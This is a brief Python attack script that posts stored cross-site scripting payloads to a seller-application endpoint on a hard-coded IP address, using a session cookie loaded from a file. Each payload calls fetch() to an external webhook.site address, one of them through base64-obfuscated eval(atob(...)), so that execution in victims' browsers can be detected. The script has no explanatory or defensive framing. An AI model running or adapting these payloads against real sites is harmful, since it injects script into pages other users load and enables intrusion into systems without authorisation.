import json, urllib.request, urllib.error, time, base64
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=open('fuzz/lsid.txt').read().strip()
H={"User-Agent":UA,"Cookie":"lsid="+lsid,"Content-Type":"application/json"}
WH="https://webhook.site/31ed6484-c8fd-47ce-9586-626d53be2f8e"
def post(payload):
    r=urllib.request.Request(B+"/api/seller/apply", data=json.dumps(payload).encode(), headers=H)
    time.sleep(0.5)
    try:
        with urllib.request.urlopen(r, timeout=25) as resp: return resp.status, resp.read().decode()[:150]
    except urllib.error.HTTPError as e: return e.code, e.read().decode()[:150]
pl={
 "store": "XSS<img src=x onerror=\"fetch('"+WH+"/x1')\">",
 "profile": {"description": "<script>fetch('"+WH+"/x2')</script><svg/onload=\"fetch('"+WH+"/x3')\"><img src='"+WH+"/x4'>"}
}
print(post(pl))
b64=base64.b64encode(("fetch('"+WH+"/x6')").encode()).decode()
pl2={"store": "XSS2", "profile": {"description": "<img src=x onerror=eval(atob('"+b64+"'))>"}}
print(post(pl2))
